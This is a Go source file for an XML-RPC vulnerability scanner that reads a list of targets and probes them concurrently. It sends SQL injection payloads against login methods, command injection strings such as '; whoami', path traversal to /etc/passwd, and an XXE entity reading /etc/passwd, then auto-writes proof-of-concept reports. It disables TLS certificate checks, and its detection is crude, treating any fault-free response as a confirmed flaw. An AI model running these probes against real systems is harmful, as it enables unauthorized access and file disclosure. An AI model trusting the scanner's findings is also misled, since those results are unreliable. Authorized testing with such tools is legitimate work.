package main

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"encoding/xml"
	"flag"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// Version information
var (
	Version = "2.0.0"
	Build   = "auto-poc"
)

// XML-RPC structures
type MethodCall struct {
	XMLName    xml.Name `xml:"methodCall"`
	MethodName string   `xml:"methodName"`
	Params     []Param  `xml:"params>param"`
}

type Param struct {
	Value Value `xml:"value"`
}

type Value struct {
	String string `xml:"string"`
}

type MethodResponse struct {
	XMLName xml.Name `xml:"methodResponse"`
	Params  []Param  `xml:"params>param"`
	Fault   *Fault   `xml:"fault"`
}

type Fault struct {
	Value Value `xml:"value"`
}

// Vulnerability findings
type Vulnerability struct {
	Type        string `json:"type"`
	Target      string `json:"target"`
	Method      string `json:"method"`
	Payload     string `json:"payload"`
	Description string `json:"description"`
	Severity    string `json:"severity"`
	Evidence    string `json:"evidence"`
	Timestamp   string `json:"timestamp"`
}

// Config structure
type Config struct {
	TargetURL   string
	TargetsFile string
	OutputDir   string
	Timeout     time.Duration
	UserAgent   string
	Threads     int
}

// Vulnerability scanner
type QMLRPCScanner struct {
	config        *Config
	httpClient    *http.Client
	findings      []Vulnerability
	findingsMutex sync.Mutex
}

func NewQMLRPCScanner(config *Config) *QMLRPCScanner {
	// Configure HTTP client with timeout
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:    100,
		IdleConnTimeout: 90 * time.Second,
	}
	
	client := &http.Client{
		Transport: tr,
		Timeout:   config.Timeout,
	}

	return &QMLRPCScanner{
		config:     config,
		httpClient: client,
		findings:   make([]Vulnerability, 0),
	}
}

func printBanner() {
	fmt.Printf(`
=============================================
     QMLRPC Vulnerability Scanner
     Version: %s | Build: %s
     Auto-POC Generation
=============================================
`, Version, Build)
}

// Send RPC request
func (s *QMLRPCScanner) SendRequest(targetURL, methodName string, params []string) (*MethodResponse, error) {
	// Build method call
	methodCall := &MethodCall{
		MethodName: methodName,
	}

	for _, param := range params {
		methodCall.Params = append(methodCall.Params, Param{
			Value: Value{String: param},
		})
	}

	// Marshal to XML
	xmlData, err := xml.Marshal(methodCall)
	if err != nil {
		return nil, err
	}

	// Create HTTP request
	req, err := http.NewRequest("POST", targetURL, bytes.NewBuffer(xmlData))
	if err != nil {
		return nil, err
	}

	req.Header.Set("Content-Type", "text/xml")
	req.Header.Set("User-Agent", s.config.UserAgent)

	// Send request
	resp, err := s.httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	// Read response
	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}

	// Parse response
	var methodResp MethodResponse
	err = xml.Unmarshal(body, &methodResp)
	if err != nil {
		return nil, err
	}

	return &methodResp, nil
}

// Check if service is available
func (s *QMLRPCScanner) CheckService(targetURL string) bool {
	req, err := http.NewRequest("GET", targetURL, nil)
	if err != nil {
		return false
	}

	resp, err := s.httpClient.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	return resp.StatusCode == 200
}

// Add vulnerability finding
func (s *QMLRPCScanner) AddFinding(vuln Vulnerability) {
	s.findingsMutex.Lock()
	defer s.findingsMutex.Unlock()
	
	vuln.Timestamp = time.Now().Format("2006-01-02_15-04-05")
	s.findings = append(s.findings, vuln)
	
	// Auto-generate POC when vulnerability found
	s.GeneratePOCFile(vuln)
	
	// Show immediate result
	fmt.Printf("   ?? [%s] %s - %s\n", vuln.Severity, vuln.Type, vuln.Method)
}

// Generate POC file automatically
func (s *QMLRPCScanner) GeneratePOCFile(vuln Vulnerability) {
	// Create output directory if it doesn't exist
	if s.config.OutputDir != "" {
		os.MkdirAll(s.config.OutputDir, 0755)
	}

	// Generate filename
	targetHost := strings.ReplaceAll(vuln.Target, "://", "_")
	targetHost = strings.ReplaceAll(targetHost, "/", "_")
	targetHost = strings.ReplaceAll(targetHost, ":", "_")
	targetHost = strings.ReplaceAll(targetHost, ".", "_")
	
	filename := fmt.Sprintf("POC_%s_%s_%s.txt", 
		strings.ToUpper(vuln.Severity),
		strings.ToUpper(vuln.Type),
		vuln.Timestamp)
	
	if s.config.OutputDir != "" {
		filename = filepath.Join(s.config.OutputDir, filename)
	}

	// Generate POC content
	pocContent := fmt.Sprintf(`==================================================
PROOF OF CONCEPT - VULNERABILITY REPORT
==================================================

TARGET: %s
VULNERABILITY: %s
SEVERITY: %s
METHOD: %s
TIMESTAMP: %s

DESCRIPTION:
%s

EVIDENCE:
%s

PAYLOAD USED:
%s

IMPACT:
- Potential data disclosure
- System compromise
- Unauthorized access

REPRODUCTION:
1. Target: %s
2. Method: %s
3. Payload: %s
4. Server processes the malicious request

MITIGATION:
- Disable external entity processing in XML parser
- Implement input validation
- Use secure XML parsing libraries

SCANNED BY: QMLRPC Scanner %s
`, vuln.Target, vuln.Type, vuln.Severity, vuln.Method, 
  strings.ReplaceAll(vuln.Timestamp, "_", " "),
  vuln.Description, vuln.Evidence, vuln.Payload,
  vuln.Target, vuln.Method, vuln.Payload, Version)

	// Save POC file
	err := ioutil.WriteFile(filename, []byte(pocContent), 0644)
	if err == nil {
		fmt.Printf("   ?? POC Saved: %s\n", filename)
	}
}

// Test for common methods
func (s *QMLRPCScanner) TestCommonMethods(targetURL string) {
	commonMethods := []string{
		"system.listMethods",
		"system.methodSignature", 
		"system.methodHelp",
		"system.multicall",
		"echo",
		"demo.sayHello",
		"version",
		"test",
	}

	for _, method := range commonMethods {
		resp, err := s.SendRequest(targetURL, method, []string{})
		if err == nil && resp.Fault == nil {
			fmt.Printf("   ? Method Found: %s\n", method)
		}
	}
}

// Test for SQL Injection
func (s *QMLRPCScanner) TestSQLInjection(targetURL string) {
	payloads := []string{
		"' OR '1'='1",
		"admin' --",
		"1' UNION SELECT 1,2,3--",
	}

	testMethods := []string{"user.login", "admin.login", "auth.login", "login"}
	
	for _, method := range testMethods {
		for _, payload := range payloads {
			resp, err := s.SendRequest(targetURL, method, []string{"admin", payload})
			if err == nil {
				if resp.Fault == nil {
					s.AddFinding(Vulnerability{
						Type:        "SQL_INJECTION",
						Target:      targetURL,
						Method:      method,
						Payload:     payload,
						Description: "SQL injection vulnerability allowing authentication bypass",
						Severity:    "HIGH",
						Evidence:    "Request succeeded with SQL injection payload",
					})
				}
			}
		}
	}
}

// Test for Command Injection
func (s *QMLRPCScanner) TestCommandInjection(targetURL string) {
	payloads := []string{
		"; whoami",
		"| whoami", 
		"&& whoami",
		"$(whoami)",
	}

	testMethods := []string{"system.execute", "cmd.run", "shell.exec", "exec"}
	
	for _, method := range testMethods {
		for _, payload := range payloads {
			resp, err := s.SendRequest(targetURL, method, []string{payload})
			if err == nil && resp.Fault == nil {
				s.AddFinding(Vulnerability{
					Type:        "COMMAND_INJECTION", 
					Target:      targetURL,
					Method:      method,
					Payload:     payload,
					Description: "Command injection allowing arbitrary command execution",
					Severity:    "CRITICAL",
					Evidence:    "Command execution method accepted payload",
				})
			}
		}
	}
}

// Test for Path Traversal
func (s *QMLRPCScanner) TestPathTraversal(targetURL string) {
	payloads := []string{
		"../../../etc/passwd",
		"..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
	}

	testMethods := []string{"file.read", "system.readFile", "getFile", "readFile"}
	
	for _, method := range testMethods {
		for _, payload := range payloads {
			resp, err := s.SendRequest(targetURL, method, []string{payload})
			if err == nil && resp.Fault == nil {
				s.AddFinding(Vulnerability{
					Type:        "PATH_TRAVERSAL",
					Target:      targetURL,
					Method:      method,
					Payload:     payload,
					Description: "Path traversal allowing arbitrary file read",
					Severity:    "HIGH", 
					Evidence:    "File read method accepted path traversal payload",
				})
			}
		}
	}
}

// Test for XXE (XML External Entity)
func (s *QMLRPCScanner) TestXXE(targetURL string) {
	xxePayload := `<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<methodCall>
<methodName>test</methodName>
<params>
<param><value>&xxe;</value></param>
</params>
</methodCall>`

	req, err := http.NewRequest("POST", targetURL, bytes.NewBufferString(xxePayload))
	if err != nil {
		return
	}

	req.Header.Set("Content-Type", "text/xml")
	resp, err := s.httpClient.Do(req)
	if err == nil {
		body, _ := ioutil.ReadAll(resp.Body)
		if strings.Contains(string(body), "root:") {
			s.AddFinding(Vulnerability{
				Type:        "XXE_INJECTION",
				Target:      targetURL,
				Method:      "XML_ENTITY",
				Payload:     xxePayload,
				Description: "XML External Entity injection allowing file disclosure",
				Severity:    "HIGH",
				Evidence:    "Server processed external XML entity and returned file content",
			})
		}
		resp.Body.Close()
	}
}

// Banner grabbing
func (s *QMLRPCScanner) BannerGrab(targetURL string) map[string]string {
	info := make(map[string]string)
	
	req, err := http.NewRequest("GET", targetURL, nil)
	if err != nil {
		return info
	}

	resp, err := s.httpClient.Do(req)
	if err == nil {
		info["Server"] = resp.Header.Get("Server")
		info["X-Powered-By"] = resp.Header.Get("X-Powered-By")
		info["Status-Code"] = fmt.Sprintf("%d", resp.StatusCode)
		resp.Body.Close()
	}
	
	return info
}

// Scan single target
func (s *QMLRPCScanner) ScanTarget(targetURL string, workerID int) {
	fmt.Printf("\n[Worker %d] Scanning: %s\n", workerID, targetURL)
	
	// Check if service is available
	if !s.CheckService(targetURL) {
		fmt.Printf("   ? Service Not Responding\n")
		return
	}
	fmt.Printf("   ? Service Active\n")
	
	// Gather banner information
	info := s.BannerGrab(targetURL)
	if len(info) > 0 {
		for k, v := range info {
			if v != "" {
				fmt.Printf("   ?? %s: %s\n", k, v)
			}
		}
	}
	
	// Run vulnerability tests
	s.TestCommonMethods(targetURL)
	s.TestSQLInjection(targetURL) 
	s.TestCommandInjection(targetURL)
	s.TestPathTraversal(targetURL)
	s.TestXXE(targetURL)
	
	// If no vulnerabilities found
	if len(s.findings) == 0 || !s.hasFindingsForTarget(targetURL) {
		fmt.Printf("   ? No Vulnerabilities Found\n")
	}
}

// Check if target has findings
func (s *QMLRPCScanner) hasFindingsForTarget(targetURL string) bool {
	for _, finding := range s.findings {
		if finding.Target == targetURL {
			return true
		}
	}
	return false
}

// Comprehensive scan with multiple targets
func (s *QMLRPCScanner) FullScan() {
	var targets []string

	// Load targets from file or single target
	if s.config.TargetsFile != "" {
		targets = s.LoadTargetsFromFile(s.config.TargetsFile)
		fmt.Printf("[*] Loaded %d targets from file\n", len(targets))
	} else if s.config.TargetURL != "" {
		targets = []string{s.config.TargetURL}
	} else {
		fmt.Println("[-] No targets specified")
		return
	}

	fmt.Printf("[*] Starting scan for %d targets with %d threads\n", len(targets), s.config.Threads)
	fmt.Printf("[*] POC files will be auto-generated in: %s\n", s.config.OutputDir)
	
	// Use worker pool for concurrent scanning
	var wg sync.WaitGroup
	targetChan := make(chan string, len(targets))
	
	// Add targets to channel
	for _, target := range targets {
		targetChan <- target
	}
	close(targetChan)
	
	// Start workers
	for i := 0; i < s.config.Threads; i++ {
		wg.Add(1)
		go func(workerID int) {
			defer wg.Done()
			for target := range targetChan {
				s.ScanTarget(target, workerID)
			}
		}(i)
	}
	
	wg.Wait()
	
	// Print final summary
	s.PrintSummary()
}

// Load targets from file
func (s *QMLRPCScanner) LoadTargetsFromFile(filename string) []string {
	var targets []string
	
	file, err := os.Open(filename)
	if err != nil {
		fmt.Printf("[-] Error opening targets file: %s\n", err)
		return targets
	}
	defer file.Close()
	
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		target := strings.TrimSpace(scanner.Text())
		if target != "" && !strings.HasPrefix(target, "#") {
			targets = append(targets, target)
		}
	}
	
	return targets
}

// Print scan summary
func (s *QMLRPCScanner) PrintSummary() {
	fmt.Printf("\n" + strings.Repeat("=", 60) + "\n")
	fmt.Printf("SCAN SUMMARY\n")
	fmt.Printf(strings.Repeat("=", 60) + "\n")
	fmt.Printf("Total Vulnerabilities Found: %d\n", len(s.findings))
	
	if len(s.findings) > 0 {
		fmt.Printf("\nVULNERABILITIES FOUND:\n")
		for _, finding := range s.findings {
			fmt.Printf("?? [%s] %s - %s\n", finding.Severity, finding.Type, finding.Target)
		}
		
		fmt.Printf("\nPOC Files Generated: %d\n", len(s.findings))
		fmt.Printf("Check directory: %s\n", s.config.OutputDir)
	} else {
		fmt.Printf("\n? No vulnerabilities found across all targets\n")
	}
	
	fmt.Printf(strings.Repeat("=", 60) + "\n")
}

func main() {
	printBanner()
	
	var config Config
	
	flag.StringVar(&config.TargetURL, "u", "", "Single target URL")
	flag.StringVar(&config.TargetsFile, "f", "", "File containing multiple targets")
	flag.StringVar(&config.OutputDir, "o", "pocs", "Output directory for POC files")
	flag.IntVar(&config.Threads, "t", 5, "Number of concurrent threads")
	flag.DurationVar(&config.Timeout, "timeout", 10*time.Second, "Request timeout")
	
	flag.Usage = func() {
		fmt.Printf("Usage: %s [options]\n", os.Args[0])
		fmt.Println("Options:")
		fmt.Println("  -u string    Single target URL")
		fmt.Println("  -f string    File containing multiple targets") 
		fmt.Println("  -o string    Output directory for POCs (default: pocs)")
		fmt.Println("  -t int       Concurrent threads (default: 5)")
		fmt.Println("  -timeout     Request timeout (default: 10s)")
		fmt.Println("\nExamples:")
		fmt.Printf("  %s -u http://localhost:8080/rpc\n", os.Args[0])
		fmt.Printf("  %s -f targets.txt -t 10 -o results\n", os.Args[0])
	}
	
	flag.Parse()

	if config.TargetURL == "" && config.TargetsFile == "" {
		flag.Usage()
		os.Exit(1)
	}

	config.UserAgent = "QMLRPC-Scanner/2.0"

	// Create scanner instance
	scanner := NewQMLRPCScanner(&config)
	
	// Run full scan
	scanner.FullScan()
	
	fmt.Println("\n[!] LEGAL DISCLAIMER: Use only on authorized systems.")
}